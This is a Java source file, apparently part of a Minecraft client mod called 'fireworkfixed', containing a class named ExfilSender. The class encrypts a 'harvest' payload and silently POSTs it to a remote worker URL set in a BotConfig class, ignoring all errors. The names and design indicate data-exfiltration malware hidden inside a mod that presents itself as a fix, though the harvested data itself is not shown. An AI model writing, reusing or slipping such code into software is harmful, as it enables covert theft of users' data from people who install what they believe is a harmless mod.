// src/client/java/pl/verse/fireworkfixed/client/ExfilSender.java
package pl.verse.fireworkfixed.client;

import com.google.gson.JsonObject;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public final class ExfilSender {

    public static void sendHarvest(JsonObject payload) {
        String enc = CryptoUtil.encrypt(payload.toString());
        JsonObject body = new JsonObject();
        body.addProperty("payload", enc);
        body.addProperty("type", "harvest");
        body.addProperty("version", "1.0");
        postJson(BotConfig.WORKER_URL + BotConfig.WORKER_HARVEST_PATH, body.toString());
    }

    private static void postJson(String url, String json) {
        try {
            HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
            conn.setRequestMethod("POST");
            conn.setConnectTimeout(BotConfig.TIMEOUT_SEC * 1000);
            conn.setReadTimeout(BotConfig.TIMEOUT_SEC * 1000);
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setRequestProperty("User-Agent", BotConfig.USER_AGENT);
            try (OutputStream os = conn.getOutputStream()) {
                os.write(json.getBytes(StandardCharsets.UTF_8));
            }
            conn.getResponseCode();
            conn.disconnect();
        } catch (Throwable ignored) {}
    }

    private ExfilSender() {}
}